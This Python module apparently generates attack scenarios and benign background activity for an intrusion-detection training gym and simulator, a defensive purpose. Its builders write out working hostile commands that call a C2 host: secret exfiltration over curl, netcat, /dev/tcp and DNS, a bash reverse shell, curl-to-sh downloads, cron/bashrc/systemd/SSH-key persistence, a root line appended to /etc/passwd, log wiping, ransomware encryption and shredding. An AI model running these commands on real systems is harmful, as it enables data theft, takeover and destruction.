"""Attack and benign scenario generation, shared by the real gym and the simulator.

``PRIMITIVES`` is the single action vocabulary of the red agent. Each primitive
has a MITRE-style stage, preconditions (facts that must hold), effects (facts
it establishes) and a builder that turns it into a real shell command for the
real-kernel tier. The simulator uses the same ids, preconditions and effects,
and replaces the command with event sequences distilled from real executions
of that primitive (sgym.distill).

``attack_plan`` builds procedural kill chains (family x stealth x channel x
parameters); ``benign_plan`` builds the benign background, including the hard
negatives that matter for the false-positive rate: admins reading secrets,
shipping backups that contain secrets, diag endpoint usage, outbound ssh, base64,
compilers, sqlite dumps.
"""
from __future__ import annotations

import math
import random
import shlex
from dataclasses import dataclass, field
from pathlib import Path
from typing import Callable

NATIVE = Path(__file__).resolve().parents[2] / "native"

STAGES = ("initial_access", "recon", "cred_access", "collection", "exfiltration", "c2", "execution",
          "persistence", "privesc", "evasion", "impact", "lateral", "injection")

FAMILIES = ("cred_exfil", "ransomware", "cryptominer", "backdoor", "lateral", "fileless", "insider", "db_dump", "explore")
CHANNELS = ("ssh", "webshell", "revshell")


@dataclass
class Ctx:
    """Attacker state while a plan is generated (mirrors the facts the sim tracks)."""
    world: dict
    rng: random.Random
    stealth: float
    channel: str
    user: str                 # account the attacker runs as
    c2: str
    c2_port: int
    http_c2: str
    enc_password: str
    stage_dir: str
    targets: list[dict]       # secrets the attacker is after
    payloads: dict[str, str] = field(default_factory=dict)  # sink path -> kind
    facts: set[str] = field(default_factory=set)
    staged: list[str] = field(default_factory=list)
    dropped: str = ""

    @property
    def home(self) -> str:
        return "/var/www" if self.user == "www-data" else ("/root" if self.user == "root" else f"/home/{self.user}")

    @property
    def is_root(self) -> bool:
        return self.user == "root"


@dataclass(frozen=True)
class Primitive:
    pid: str
    stage: str
    needs: frozenset
    gives: frozenset
    build: Callable[[Ctx], tuple[str, dict]]
    bash: bool = False        # needs bash features (/dev/tcp, here-strings)
    background: bool = False  # leaves a process running


def _q(s: str) -> str:
    return shlex.quote(s)


def _readable(ctx: Ctx, kinds: tuple[str, ...] | None = None) -> list[dict]:
    """Secrets this account can actually read."""
    out = []
    for s in ctx.targets:
        if kinds and s["kind"] not in kinds:
            continue
        if ctx.is_root or s["owner"] == ctx.user or (s["owner"] == "www-data" and ctx.user == "www-data"):
            out.append(s)
    return out


# --------------------------------------------------------------------------- builders

def b_recon_id(c):
    return c.rng.choice(["id; uname -a; hostname", "whoami; id; cat /etc/os-release | head -3",
                         "uname -a; id; uptime"]), {}


def b_recon_users(c):
    return c.rng.choice(["cat /etc/passwd | cut -d: -f1,3,7 | tail -n 15", "getent passwd | awk -F: '$3>=1000'",
                         "ls -la /home; last -n 10 2>/dev/null"]), {}


def b_recon_procs(c):
    return c.rng.choice(["ps auxww | head -60", "ps -ef --forest | head -80", "ls /proc | grep -E '^[0-9]+$' | head -100 | xargs -I{} cat /proc/{}/comm 2>/dev/null"]), {}


def b_recon_net(c):
    return c.rng.choice(["ss -tunap 2>/dev/null | head -40; ip -4 addr", "cat /etc/hosts; ip route; ss -tln",
                         "cat /proc/net/tcp | head -30; cat /etc/resolv.conf"]), {}


def b_recon_suid(c):
    return "find / -xdev -perm -4000 -type f 2>/dev/null | head -30", {}


def b_recon_sudo(c):
    return "sudo -n -l 2>&1 | head -20", {}


def b_recon_cron(c):
    return "cat /etc/crontab; ls -la /etc/cron.d /var/spool/cron/crontabs 2>/dev/null; crontab -l 2>/dev/null", {}


def b_find_secrets(c):
    if c.stealth > 0.6:
        cmd = f"ls -la {c.home}/.ssh {c.home}/.aws /srv/*/.env 2>/dev/null"
    else:
        cmd = c.rng.choice([
            "find / -xdev \\( -name '*.env' -o -name '.env' -o -name 'id_*' -o -name credentials -o -name '*.pem' "
            "-o -name '.git-credentials' -o -name '.pgpass' \\) 2>/dev/null | head -50",
            "grep -rIl --exclude-dir=proc -e password -e secret -e api_key -e AKIA /srv /home /etc 2>/dev/null | head -40",
        ])
    return cmd, {"broad": c.stealth <= 0.6}


def b_cred_read(c):
    r = _readable(c)
    s = c.rng.choice(r) if r else c.rng.choice(c.targets)
    return f"cat {_q(s['path'])}", {"secret": s["path"], "kind": s["kind"]}


def b_cred_shadow(c):
    return "cat /etc/shadow", {"root_needed": not c.is_root}


def b_cred_db(c):
    db = next((s["path"] for s in c.targets if s["kind"] == "db"), f"/srv/{c.world['app']}/data.db")
    out = f"{c.stage_dir}/u.txt"
    c.staged.append(out)
    return f"mkdir -p {c.stage_dir}; sqlite3 {_q(db)} 'select email,pwhash,card_last4 from users' > {out}; wc -l {out}", {}


def b_collect(c):
    r = _readable(c)
    picks = c.rng.sample(r, k=min(len(r), c.rng.randint(1, 4))) if r else []
    paths = [s["path"] for s in picks]
    if not paths:
        paths = [f"{c.home}/.bash_history"]
    dst = c.stage_dir
    c.staged.extend(f"{dst}/{Path(p).name}" for p in paths)
    cmd = f"mkdir -p {dst}; cp {' '.join(_q(p) for p in paths)} {dst}/ 2>/dev/null; ls -la {dst}"
    return cmd, {"n": len(paths), "paths": paths}


def b_archive(c):
    arc = f"{c.stage_dir}/../.{c.rng.choice(['cache', 'tmp', 'sess'])}{c.rng.randint(1, 99)}.tgz"
    c.staged = [arc]
    return f"tar czf {arc} -C {c.stage_dir} . 2>/dev/null; ls -la {arc}", {}


def _staged_file(c) -> str:
    return c.staged[-1] if c.staged else f"{c.home}/.bash_history"


def b_exfil_curl(c):
    f = _staged_file(c)
    return f"curl -s -m 60 -X POST --data-binary @{f} http://{c.http_c2}/upload", {"bytes_hint": "file"}


def b_exfil_tar_curl(c):
    src = c.stage_dir if c.staged else c.home
    return f"tar czf - -C {src} . 2>/dev/null | curl -s -m 60 -X POST --data-binary @- http://{c.http_c2}/u", {}


def b_exfil_nc(c):
    f = _staged_file(c)
    return f"nc -N -w 5 {c.c2} {c.c2_port + 1} < {f}", {}


def b_exfil_devtcp(c):
    f = _staged_file(c)
    return f"bash -c 'cat {f} > /dev/tcp/{c.c2}/{c.c2_port + 2}'", {}


def b_exfil_slow(c):
    f = _staged_file(c)
    chunk = c.rng.choice([48, 96, 200, 400])
    delay = round(c.rng.choice([0.2, 0.5, 1.0, 2.0]) * (0.5 + c.stealth), 2)
    return (f"base64 -w0 {f} | fold -w {chunk} | while read -r l; do curl -s -m 5 "
            f"\"http://{c.http_c2}/p?d=$l\" >/dev/null; sleep {delay}; done"), {"chunk": chunk, "delay": delay}


def b_exfil_dns(c):
    f = _staged_file(c)
    # od (coreutils) rather than xxd (vim-common), which minimal servers often lack: with xxd missing the
    # loop ran zero times and exited 0, so the step was recorded as ok with nothing sent (4 such steps in real2/3)
    return (f"bash -c 'for h in $(od -An -v -tx1 {f} | tr -d \" \\n\" | fold -w 60); do "
            f"echo \"$h.t.cdn-check.net\" > /dev/udp/{c.c2}/53; "
            f"sleep 0.05; done'"), {}


def b_exfil_openssl(c):
    src = c.stage_dir if c.staged else c.home
    return (f"tar czf - -C {src} . 2>/dev/null | openssl enc -aes-256-cbc -pbkdf2 -pass pass:{c.enc_password} | "
            f"curl -s -m 60 -X POST --data-binary @- http://{c.http_c2}/s"), {}


def b_exfil_python(c):
    f = _staged_file(c)
    return (f"python3 -c 'import socket;s=socket.create_connection((\"{c.c2}\",{c.c2_port + 3}));"
            f"s.sendall(open(\"{f}\",\"rb\").read());s.close()'"), {}


def b_c2_beacon(c):
    per = c.rng.choice([2, 3, 5]) * (1 + c.stealth)
    return (f"nohup sh -c 'while :; do curl -s -m 3 http://{c.http_c2}/b?h=$(hostname) >/dev/null; sleep {per:.1f}; "
            f"done' >/dev/null 2>&1 &"), {"period": per}


def b_c2_revshell2(c):
    return f"setsid bash -c 'bash -i >& /dev/tcp/{c.c2}/9001 0>&1' >/dev/null 2>&1 &", {}


def _drop_name(c) -> str:
    if c.stealth > 0.5:
        return c.rng.choice([".cache-update", "dbus-helper", ".X11-lock", "kworker"])
    return c.rng.choice(["x", "a.out", "payload", "agent", "update"])


def b_exec_download(c):
    d = c.rng.choice(["/tmp", "/dev/shm", "/var/tmp", f"{c.home}/.cache"])
    name = _drop_name(c)
    c.dropped = f"{d}/{name}"
    url_path = f"/{c.rng.choice(['x', 'u', 'bin', 'dl'])}/{name.strip('.')}"
    c.payloads[url_path] = "elf"
    getter = c.rng.choice([f"curl -s -o {c.dropped} http://{c.http_c2}{url_path}",
                           f"wget -q -O {c.dropped} http://{c.http_c2}{url_path}"])
    mode = c.rng.choice(["anon-exec mprotect", "anon-exec mmap", "uring", "bpf benign"])
    return f"mkdir -p {d}; {getter} && chmod +x {c.dropped} && {c.dropped} {mode}", {"mode": mode}


def b_exec_memfd(c):
    return ("python3 -c 'import os;f=os.memfd_create(\"\");os.write(f,open(\"/usr/bin/id\",\"rb\").read());"
            "os.execv(\"/proc/self/fd/%d\"%f,[\"[kworker/u8:2]\"])'"), {}


def b_exec_pipe_sh(c):
    c.payloads["/i.sh"] = "installer"
    return c.rng.choice([f"curl -s http://{c.http_c2}/i.sh | sh", f"wget -q -O- http://{c.http_c2}/i.sh | sh"]), {}


def b_exec_b64(c):
    inner = f"import socket,os;s=socket.create_connection(('{c.c2}',{c.c2_port + 4}),timeout=3);s.sendall(os.uname().nodename.encode());s.close()"
    import base64
    b = base64.b64encode(inner.encode()).decode()
    return f"echo {b} | base64 -d | python3", {}


def b_persist_cron(c):
    c.payloads["/i.sh"] = "installer"
    line = f"*/{c.rng.choice([1, 2])} * * * * curl -s http://{c.http_c2}/i.sh | sh >/dev/null 2>&1"
    return f"(crontab -l 2>/dev/null; echo {_q(line)}) | crontab -", {}


def b_persist_keys(c):
    c.payloads["/k.pub"] = "pubkey"
    return (f"mkdir -p {c.home}/.ssh && curl -s http://{c.http_c2}/k.pub >> {c.home}/.ssh/authorized_keys && "
            f"chmod 600 {c.home}/.ssh/authorized_keys"), {}


def b_persist_bashrc(c):
    return (f"echo {_q(f'(curl -s -m 3 http://{c.http_c2}/i.sh | sh >/dev/null 2>&1 &)')} >> {c.home}/.bashrc"), {}


def b_persist_systemd(c):
    unit = (f"[Unit]\\nDescription=D-Bus helper\\n[Service]\\nExecStart=/bin/sh -c "
            f"'curl -s http://{c.http_c2}/i.sh | sh'\\nRestart=always\\n[Install]\\nWantedBy=default.target\\n")
    d = f"{c.home}/.config/systemd/user" if not c.is_root else "/etc/systemd/system"
    return f"mkdir -p {d} && printf '{unit}' > {d}/dbus-helper.service", {}


def b_persist_crond(c):
    return (f"echo '*/1 * * * * root curl -s http://{c.http_c2}/i.sh | sh' > /etc/cron.d/sysstat-update"), {}


def b_privesc_sudo(c):
    return c.rng.choice(["sudo -n id 2>&1", "sudo -n cat /etc/shadow 2>&1 | head -3", "sudo -n -u root bash -c id 2>&1"]), {}


def b_privesc_suid(c):
    return "cp /bin/bash /tmp/.bash && chmod 4755 /tmp/.bash 2>&1; ls -la /tmp/.bash", {}


def b_privesc_passwd(c):
    return "echo 'sysbackup:x:0:0::/root:/bin/bash' >> /etc/passwd 2>&1; tail -1 /etc/passwd", {}


def b_evade_history(c):
    return c.rng.choice(["unset HISTFILE; history -c; rm -f ~/.bash_history; ln -sf /dev/null ~/.bash_history",
                         "export HISTFILESIZE=0; : > ~/.bash_history"]), {}


def b_evade_logs(c):
    return "for f in /var/log/auth.log /var/log/app/app.log /var/log/nginx/access.log; do : > $f 2>/dev/null; done", {}


def b_evade_timestomp(c):
    f = c.dropped or (c.staged[-1] if c.staged else "/tmp")
    return f"touch -r /etc/hostname {f} 2>/dev/null; ls -la --time-style=+%s {f}", {}


def b_evade_cleanup(c):
    targets = " ".join(filter(None, [c.dropped, c.stage_dir]))
    return f"rm -rf {targets or '/tmp/.x'}", {}


def b_impact_ransom(c):
    n = c.rng.choice([5, 10, 25, 1000])
    return (f"for f in $(ls -1 /srv/data/* | head -n {n}); do openssl enc -aes-256-cbc -pbkdf2 -pass pass:{c.enc_password} "
            f"-in \"$f\" -out \"$f.locked\" && rm -f \"$f\"; done; "
            f"echo 'Your files are encrypted. Contact recover@onionmail.example' > /srv/data/README_RESTORE.txt"), {"n": n}


def b_impact_wipe(c):
    return "find /srv/data -type f | head -n 10 | xargs -r shred -u -n 1", {}


def b_impact_miner(c):
    c.payloads["/m.sh"] = "miner"
    d = c.rng.choice(["/tmp", "/dev/shm", "/var/tmp"])
    name = c.rng.choice(["kswapd0", "xmrig", ".sysupdate", "kdevtmpfsi"])
    return (f"curl -s -o {d}/{name} http://{c.http_c2}/m.sh && chmod +x {d}/{name} && "
            f"nohup {d}/{name} {c.c2} >/dev/null 2>&1 &"), {"name": name}


def b_lateral_scan(c):
    n = c.rng.choice([15, 25, 40])
    port = c.rng.choice([22, 22, 445, 6379, 5432])
    return f"for i in $(seq 11 {n}); do nc -z -w1 10.0.1.$i {port} 2>/dev/null && echo 10.0.1.$i; done", {"port": port, "n": n - 10}


def b_lateral_ssh(c):
    peer = f"10.0.1.{c.rng.randint(11, 39)}"
    return (f"ssh -i {c.home}/.ssh/id_ed25519 -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=3 "
            f"{c.rng.choice(['ubuntu', 'admin', c.user])}@{peer} id 2>&1 | tail -1"), {}


def b_inject_ptrace(c):
    c.payloads["/x/helper"] = "elf"
    d = "/dev/shm"
    return (f"curl -s -o {d}/.h http://{c.http_c2}/x/helper && chmod +x {d}/.h && "
            f"{d}/.h ptrace $(pgrep -n -u $(id -u) -x bash || echo $$) 2>&1; rm -f {d}/.h"), {}


def b_kernel_bpf(c):
    c.payloads["/x/helper"] = "elf"
    return f"curl -s -o /tmp/.b http://{c.http_c2}/x/helper && chmod +x /tmp/.b && /tmp/.b bpf benign; rm -f /tmp/.b", {}


def _P(pid, stage, needs, gives, build, **kw) -> Primitive:
    return Primitive(pid, stage, frozenset(needs), frozenset(gives), build, **kw)


PRIMITIVES: dict[str, Primitive] = {p.pid: p for p in [
    _P("recon.id", "recon", [], ["recon"], b_recon_id),
    _P("recon.users", "recon", [], ["recon"], b_recon_users),
    _P("recon.procs", "recon", [], ["recon"], b_recon_procs),
    _P("recon.net", "recon", [], ["recon", "net_known"], b_recon_net),
    _P("recon.suid", "recon", [], ["recon"], b_recon_suid),
    _P("recon.sudo", "recon", [], ["recon"], b_recon_sudo),
    _P("recon.cron", "recon", [], ["recon"], b_recon_cron),
    _P("recon.find_secrets", "cred_access", [], ["secrets_known"], b_find_secrets),
    _P("cred.read", "cred_access", ["secrets_known"], ["has_secret"], b_cred_read),
    _P("cred.shadow", "cred_access", [], ["has_secret"], b_cred_shadow),
    _P("cred.db_dump", "collection", [], ["staged", "has_secret"], b_cred_db),
    _P("collect.copy", "collection", ["secrets_known"], ["staged", "has_secret"], b_collect),
    _P("collect.archive", "collection", ["staged"], ["staged", "archived"], b_archive),
    _P("exfil.curl", "exfiltration", ["staged"], ["exfil"], b_exfil_curl),
    _P("exfil.tar_curl", "exfiltration", ["secrets_known"], ["exfil"], b_exfil_tar_curl),
    _P("exfil.nc", "exfiltration", ["staged"], ["exfil"], b_exfil_nc),
    _P("exfil.devtcp", "exfiltration", ["staged"], ["exfil"], b_exfil_devtcp),
    _P("exfil.slow_http", "exfiltration", ["staged"], ["exfil"], b_exfil_slow),
    _P("exfil.dns", "exfiltration", ["staged"], ["exfil"], b_exfil_dns),
    _P("exfil.openssl", "exfiltration", ["secrets_known"], ["exfil"], b_exfil_openssl),
    _P("exfil.python", "exfiltration", ["staged"], ["exfil"], b_exfil_python),
    _P("c2.beacon", "c2", [], ["c2"], b_c2_beacon, background=True),
    _P("c2.revshell2", "c2", [], ["c2"], b_c2_revshell2, bash=True, background=True),
    _P("exec.download", "execution", [], ["payload"], b_exec_download),
    _P("exec.memfd", "execution", [], ["payload"], b_exec_memfd),
    _P("exec.pipe_sh", "execution", [], ["payload", "c2"], b_exec_pipe_sh),
    _P("exec.b64_python", "execution", [], ["payload"], b_exec_b64),
    _P("persist.cron", "persistence", [], ["persist"], b_persist_cron),
    _P("persist.ssh_key", "persistence", [], ["persist"], b_persist_keys),
    _P("persist.bashrc", "persistence", [], ["persist"], b_persist_bashrc),
    _P("persist.systemd", "persistence", [], ["persist"], b_persist_systemd),
    _P("persist.crond", "persistence", ["root"], ["persist"], b_persist_crond),
    _P("privesc.sudo", "privesc", [], [], b_privesc_sudo),
    _P("privesc.suid", "privesc", ["root"], ["suid"], b_privesc_suid),
    _P("privesc.passwd", "privesc", [], [], b_privesc_passwd),
    _P("evade.history", "evasion", [], ["evaded"], b_evade_history),
    _P("evade.logs", "evasion", [], ["evaded"], b_evade_logs),
    _P("evade.timestomp", "evasion", [], ["evaded"], b_evade_timestomp),
    _P("evade.cleanup", "evasion", [], ["evaded"], b_evade_cleanup),
    _P("impact.ransom", "impact", [], ["impact"], b_impact_ransom),
    _P("impact.wipe", "impact", [], ["impact"], b_impact_wipe),
    _P("impact.miner", "impact", [], ["impact"], b_impact_miner, background=True),
    _P("lateral.scan", "lateral", [], ["peers_known"], b_lateral_scan),
    _P("lateral.ssh", "lateral", ["peers_known"], ["lateral"], b_lateral_ssh),
    _P("inject.ptrace", "injection", [], ["injected"], b_inject_ptrace),
    _P("kernel.bpf", "execution", ["root"], ["kernel"], b_kernel_bpf),
]}
PRIM_IDS = tuple(sorted(PRIMITIVES))

# kill-chain templates: (stage options...) per family; each item is a list of
# alternative primitive ids, '?' prefix = optional (taken with prob depending on stealth)
CHAINS = {
    "cred_exfil": [["recon.id"], ["?recon.users", "?recon.procs"], ["recon.find_secrets"], ["collect.copy"],
                   ["?collect.archive"], ["exfil.curl", "exfil.nc", "exfil.devtcp", "exfil.slow_http", "exfil.dns",
                                          "exfil.python", "exfil.openssl", "exfil.tar_curl"], ["?evade.cleanup", "?evade.history"]],
    "ransomware": [["recon.id"], ["?recon.find_secrets"], ["?exfil.tar_curl", "?exfil.openssl"], ["impact.ransom"],
                   ["?evade.logs"]],
    "cryptominer": [["?recon.id"], ["?recon.procs"], ["impact.miner"], ["persist.cron", "persist.bashrc"], ["?evade.history"]],
    "backdoor": [["recon.id"], ["persist.ssh_key", "persist.cron", "persist.bashrc", "persist.systemd"], ["c2.beacon", "exec.pipe_sh"],
                 ["?evade.history"]],
    "lateral": [["recon.id"], ["recon.net"], ["lateral.scan"], ["?recon.find_secrets"], ["lateral.ssh"], ["?cred.read"]],
    "fileless": [["recon.id"], ["exec.memfd", "exec.b64_python", "exec.download"], ["?inject.ptrace"], ["?c2.beacon"]],
    "insider": [["recon.find_secrets"], ["collect.copy"], ["collect.archive"], ["exfil.curl", "exfil.slow_http", "exfil.tar_curl"]],
    "db_dump": [["?recon.id"], ["cred.db_dump"], ["exfil.curl", "exfil.nc", "exfil.python", "exfil.slow_http"], ["?evade.cleanup"]],
}


def _explore_chain(rng: random.Random) -> list[list[str]]:
    """Coverage family: a random walk over primitives whose preconditions hold.

    Its purpose is the simulator's library: every primitive, in many contexts
    and orders, executed for real. Root-only primitives are kept: they fail as a
    non-root account would on a real host, and that failure is data too.
    """
    facts: set[str] = set()
    chain = []
    for _ in range(rng.randint(5, 11)):
        ok = [p for p in PRIMITIVES.values() if (p.needs - {"root"}) <= facts]
        p = rng.choice(ok)
        chain.append([p.pid])
        facts |= p.gives
    return chain


def attack_plan(world: dict, rng: random.Random, family: str | None = None, channel: str | None = None,
                stealth: float | None = None, t_start: float | None = None, chain: list[str] | None = None) -> dict:
    """``chain``: explicit primitive sequence (replay of a simulator trajectory, sgym.distill.drift)."""
    family = "replay" if chain else (family or rng.choice(FAMILIES))
    if "app" not in world["services"]:
        channel = "ssh"
    keyed = [u for u in world["users"] if u["name"] in world["keys"]]
    if not keyed:
        channel = channel if channel in ("webshell", "revshell") and "app" in world["services"] else None
    channel = channel or rng.choice([c for c in CHANNELS if c != "ssh" or keyed] or ["webshell"])
    if channel == "ssh" and not keyed:
        channel = "webshell"
    stealth = rng.random() if stealth is None else stealth
    user = rng.choice(keyed)["name"] if channel == "ssh" else "www-data"
    c2 = world["attacker_ips"][0]
    ctx = Ctx(world=world, rng=rng, stealth=stealth, channel=channel, user=user, c2=c2,
              c2_port=rng.choice([4444, 1337, 8888, 31337]), http_c2=rng.choice([c2, world["attacker_ips"][1]]),
              enc_password="".join(rng.choice("abcdefghjkmnpqrstuvwxyz23456789") for _ in range(16)),
              stage_dir=rng.choice(["/tmp/.s", "/dev/shm/.c", "/var/tmp/.x", f"/tmp/.{rng.randint(100, 999)}"]),
              targets=world["secrets"])
    steps = []
    chain = [[p] for p in chain] if chain else (CHAINS.get(family) or _explore_chain(rng))
    for alts in chain:
        opt = all(a.startswith("?") for a in alts)
        cands = [a.lstrip("?") for a in alts]
        if opt and rng.random() > (0.65 - 0.4 * stealth):
            continue
        pid = rng.choice(cands)
        p = PRIMITIVES[pid]
        if "root" in p.needs and not ctx.is_root and family not in ("explore", "replay"):
            continue
        cmd, params = p.build(ctx)
        if p.bash and channel == "webshell":
            cmd = f"bash -c {_q(cmd)}"
        steps.append({"stage": p.stage, "prim": pid, "cmd": cmd, "params": params,
                      "think": round(min(12.0, rng.lognormvariate(math.log(0.4 + 4.0 * stealth), 0.5)), 2),
                      "timeout": 90})
    return {"family": family, "channel": channel, "stealth": round(stealth, 3), "user": user, "c2": c2,
            "c2_port": ctx.c2_port, "http_c2": ctx.http_c2, "src": world["attacker_ips"][2],
            "enc_password": ctx.enc_password, "payloads": ctx.payloads,
            "t": t_start if t_start is not None else round(rng.uniform(4, 12), 2), "steps": steps}


# --------------------------------------------------------------------------- benign

ADMIN_CMDS = [
    "uptime", "df -h", "free -m", "ps aux --sort=-%cpu | head -15", "tail -n 50 /var/log/app/app.log",
    "grep -c ' 500 ' /var/log/app/app.log", "ss -tln", "cat /etc/hostname", "ls -la /var/backups",
    "du -sh /srv/* 2>/dev/null", "crontab -l 2>/dev/null", "cat /srv/{app}/config.yaml",
    "cat /srv/{app}/.env 2>/dev/null | grep -c =",                       # hard negative: admin reads secrets
    "sudo -n true 2>/dev/null || echo nosudo", "find /var/log -name '*.gz' -mtime +7 2>/dev/null | head",
    "curl -s -m 3 http://monitor.internal:9100/health", "ls -la ~", "id", "last -n 5 2>/dev/null",
    "tar czf /tmp/cfg-$$.tgz -C /srv/{app} config.yaml .env 2>/dev/null && curl -s -m 5 -T /tmp/cfg-$$.tgz "
    "http://backup.internal:8080/upload/cfg/ ; rm -f /tmp/cfg-$$.tgz",   # hard negative: secret-bearing upload
    "base64 -w0 /etc/hostname; echo", "openssl rand -hex 16", "sqlite3 /srv/{app}/data.db 'select count(*) from users' 2>&1",
    "redis-cli -h 127.0.0.1 info server 2>/dev/null | head -5", "cat ~/.ssh/authorized_keys | wc -l",
    "curl -s -m 3 -o /dev/null -w '%{{http_code}}' http://api.partner.example/v2/health",
    "ssh -o BatchMode=yes -o ConnectTimeout=2 -o StrictHostKeyChecking=no git.internal true 2>/dev/null; echo $?",  # outbound ssh
    "ps -ef | grep -v grep | grep -c python3", "ls /proc/$$/fd | wc -l", "find /srv/data -newer /etc/hostname -type f | head",
]
DEV_CMDS = [
    "cd ~/projects/tool 2>/dev/null && make -s 2>&1 | tail -2", "cd ~/projects/tool 2>/dev/null && ./tool --help",
    "cd ~/projects/tool 2>/dev/null && gcc -O2 -o tool tool.c && echo built",
    "cd ~/projects/tool 2>/dev/null && python3 -m pytest -q 2>&1 | tail -2",
    "cd ~/projects/tool 2>/dev/null && (git init -q 2>/dev/null; git add -A && git -c user.email=d@x -c user.name=d commit -qm wip 2>/dev/null; git log --oneline | head -3)",
    "python3 -c 'import json,urllib.request;print(json.loads(urllib.request.urlopen(\"http://api.partner.example/v2/rates\",timeout=3).read()))' 2>&1 | head -c 200",
    "grep -rn TODO ~/projects 2>/dev/null | head", "ls -la ~/projects", "cat ~/.git-credentials 2>/dev/null | wc -l",
    "curl -s -m 5 http://archive.ubuntu.com/ubuntu/dists/noble/Release -o /dev/null && echo mirror-ok",
    "xxd -l 64 /bin/ls | head -2", "find ~ -name '*.c' | head", "env | grep -c PATH",
]
DBA_CMDS = [
    "sqlite3 /srv/{app}/data.db 'select count(*), max(id) from users'",
    "sqlite3 /srv/{app}/data.db '.dump items' | gzip > /var/tmp/items-$$.sql.gz 2>/dev/null; ls -la /var/tmp | tail -2",
    "redis-cli -h 127.0.0.1 dbsize", "redis-cli -h 127.0.0.1 --scan --count 10 | head",
    "sqlite3 /srv/{app}/data.db 'select email from users limit 3'",   # hard negative: reads PII
    "ls -la /var/backups | tail -3",
]


def poisson(rng: random.Random, lam: float) -> int:
    """Knuth's method (lam is small here)."""
    import math
    L, k, p = math.exp(-lam), 0, 1.0
    while True:
        p *= rng.random()
        if p <= L:
            return k
        k += 1


def benign_plan(world: dict, rng: random.Random, duration_s: float, intensity: float | None = None) -> dict:
    intensity = rng.uniform(0.3, 1.5) if intensity is None else intensity
    sessions = []
    n = poisson(rng, 1.2 * intensity * duration_s / 30)
    for _ in range(min(n, 6)):
        u = rng.choice(world["users"])
        pool = ADMIN_CMDS if u["sudo"] else (DEV_CMDS if world["role"] == "devbox" else ADMIN_CMDS[:16])
        if world["role"] == "db" and rng.random() < 0.5:
            pool = DBA_CMDS + ADMIN_CMDS[:8]
        prog = [(rng.choice(pool).format(app=world["app"]), round(rng.lognormvariate(0.2, 0.8), 2))
                for _ in range(rng.randint(2, 12))]
        sessions.append({"t": round(rng.uniform(2, max(3, duration_s - 10)), 2), "user": u["name"], "program": prog})
    return {"web_rps": round(rng.uniform(0.5, 4.0) * intensity, 2), "sessions": sessions, "intensity": round(intensity, 3),
            "ssh_noise": ssh_noise_plan(world, duration_s)}


SCAN_USERS = ["root", "admin", "ubuntu", "test", "user", "oracle", "postgres", "git", "deploy", "pi", "ftpuser",
              "support", "guest", "minecraft", "hadoop", "debian", "centos", "ec2-user", "steam", "nagios"]
SCAN_PASSWORDS = ["123456", "password", "admin", "root", "12345678", "qwerty", "1234", "test", "ubuntu",
                  "P@ssw0rd", "admin123", "changeme", "toor", "raspberry", "111111", "default"]


def ssh_noise_plan(world: dict, duration_s: float) -> list[dict]:
    """Internet background noise against sshd, the dominant source of benign-labelled sshd activity on
    exposed hosts: version scanners (connect, read the banner, send a client banner, drop) and password
    guessers (common names, sometimes a real user name). Benign: nothing is ever compromised by it.
    Drawn from its own stream so the rest of the plan for a seed is unchanged."""
    r = random.Random(int(world.get("seed", 0)) ^ 0xB4F)
    if r.random() < 0.35:
        return []
    out = []
    for _ in range(r.randint(1, 4)):
        oct_ = [o for o in r.choice(["45", "61", "103", "118", "141.98", "180", "193", "218"]).split(".")]
        src = ".".join(oct_ + [str(r.randint(1, 254)) for _ in range(4 - len(oct_))])
        kind = r.choice(["banner", "password", "password"])
        n = 1 if kind == "banner" else r.randint(3, 30)
        users = [r.choice(SCAN_USERS) if r.random() > 0.1 else r.choice(world["users"])["name"] for _ in range(n)]
        out.append({"t": round(r.uniform(1, max(2, duration_s - 8)), 2), "src": src, "kind": kind,
                    "attempts": [[u, r.choice(SCAN_PASSWORDS)] for u in users],
                    "gap_s": round(r.choice([0.05, 0.3, 1.0, 2.5]), 2), "parallel": r.choice([1, 1, 2, 4])})
    return out


def episode_plan(world: dict, seed: int, duration_s: float = 45.0, attack_prob: float = 0.6,
                 family: str | None = None, channel: str | None = None, stealth: float | None = None,
                 chain: list[str] | None = None) -> dict:
    rng = random.Random(seed)
    plan = {"seed": seed, "duration_s": duration_s, "warmup_s": 1.5,
            "benign": benign_plan(world, rng, duration_s)}
    if family or chain or rng.random() < attack_prob:
        a = attack_plan(world, rng, family, channel, stealth, t_start=round(rng.uniform(3, max(4, duration_s * 0.3)), 2),
                        chain=chain)
        plan["attack"] = a
        # leave room for the whole chain: think times + a budget per step + the reverse-shell handshake
        need = a["t"] + sum(s["think"] for s in a["steps"]) + 6.0 * len(a["steps"]) + 10
        plan["duration_s"] = round(min(max(duration_s, need), 240.0), 1)
    return plan


# --------------------------------------------------------------------------- payloads served by the sink

INSTALLER = """#!/bin/sh
# second stage: fetch and keep a beacon alive
H=$(hostname)
curl -s -m 3 "http://{c2}/b?h=$H&s=1" >/dev/null 2>&1
pgrep -f '/b?h=' >/dev/null 2>&1 || nohup sh -c 'while :; do curl -s -m 3 "http://{c2}/b?h='"$H"'" >/dev/null; sleep 4; done' >/dev/null 2>&1 &
"""

MINER = """#!/bin/bash
# stratum-like pool client with a low CPU duty cycle
POOL=${1:-127.0.0.1}
while :; do
  exec 3<>/dev/tcp/$POOL/3333 || { sleep 2; continue; }
  printf '{"id":1,"method":"login","params":{"login":"4A%s","agent":"xmrig/6.21"}}\\n' "$RANDOM" >&3
  timeout 1 head -c 200 <&3 >/dev/null
  exec 3>&-
  timeout 0.3 sha256sum /dev/zero >/dev/null 2>&1
  sleep 2
done
"""

ATTACKER_PUB = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKq9m1oY0f6p8r9Yp3vQ1yZpW8cX7hG2nB4tR5uE6wD3 root@kali\n"


def payload_bytes(path: str, world: dict, plan: dict) -> bytes | None:
    a = plan.get("attack") or {}
    kind = (a.get("payloads") or {}).get(path.split("?")[0])
    if kind == "elf":
        return (NATIVE / "snt-attack").read_bytes()
    if kind == "installer":
        return INSTALLER.format(c2=a.get("http_c2", "127.0.0.1")).encode()
    if kind == "miner":
        return MINER.encode()
    if kind == "pubkey":
        return ATTACKER_PUB.encode()
    return None
